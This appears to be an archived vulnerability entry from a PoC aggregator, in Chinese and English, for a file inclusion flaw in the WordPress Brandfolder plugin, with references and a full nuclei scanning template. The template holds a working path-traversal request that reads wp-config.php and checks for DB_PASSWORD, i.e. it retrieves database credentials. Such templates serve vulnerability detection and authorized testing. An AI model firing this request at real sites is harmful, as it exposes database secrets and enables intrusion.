---
title: 'brandfolder-lfi: Wordpress Brandfolder - Remote/Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: Wordpress Brandfolder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/brandfolder-lfi.yaml
biupoc_url: https://poc.biu.life/ti/YGPl5Dui6Fhw-hroE1YwcB6ka1Aj4S3kYpWCLyXOTEvF4TdNPKuvgqP52uscEGrR6qsNI6jXI-G7CCt5Ekfou9Kl24DnUuKadT3G15j3kIe7RwyH
references:
- https://www.exploit-db.com/exploits/39591
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0/
- https://wpscan.com/vulnerability/f850e182-f9c6-4264-b2b1-e587447fe4b1/
- https://vulners.com/patchstack/PATCHSTACK:FE15ED1578744651BC3E62DB9EAB5D8B
- https://0xdf.gitlab.io/2022/11/05/htb-moderators.html
- https://plugins.trac.wordpress.org/changeset/1377152/brandfolder
---

# brandfolder-lfi: Wordpress Brandfolder - Remote/Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YGPl5Dui6Fhw-hroE1YwcB6ka1Aj4S3kYpWCLyXOTEvF4TdNPKuvgqP52uscEGrR6qsNI6jXI-G7CCt5Ekfou9Kl24DnUuKadT3G15j3kIe7RwyH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wordpress Brandfolder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Brandfolder allows remote attackers to access arbitrary files that reside on the local and remote server and disclose their content.

## PoC

```yaml
id: brandfolder-lfi

info:
  name: Wordpress Brandfolder - Remote/Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Brandfolder allows remote attackers to access arbitrary files that reside on the local and remote server and disclose their content.
  reference:
    - https://www.exploit-db.com/exploits/39591
    - https://cxsecurity.com/issue/WLB-2016030120
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: lfi,rfi,edb,wordpress,wp-plugin,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/brandfolder/callback.php?wp_abspath=../../../wp-config.php%00'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022074fce76a05fb2e9ab6af1ad40c9e1a0db5499ff83eb0cd9edd4375eda0964287022100dc10d7f5ed7485ffd587c10bb21a2ed24da5a3d7a2d727282d7b52858651e2da:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_brandfolder-lfi-wordpress-brandfolder-remote-local-file-inclusion.yaml`](../../pocs/2025/2025_brandfolder-lfi-wordpress-brandfolder-remote-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/brandfolder-lfi.yaml
- https://www.exploit-db.com/exploits/39591
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-brandfolder-digital-asset-management-simplified-local-remote-file-inclusion-3-0/
- https://wpscan.com/vulnerability/f850e182-f9c6-4264-b2b1-e587447fe4b1/
- https://vulners.com/patchstack/PATCHSTACK:FE15ED1578744651BC3E62DB9EAB5D8B
- https://0xdf.gitlab.io/2022/11/05/htb-moderators.html
- https://plugins.trac.wordpress.org/changeset/1377152/brandfolder
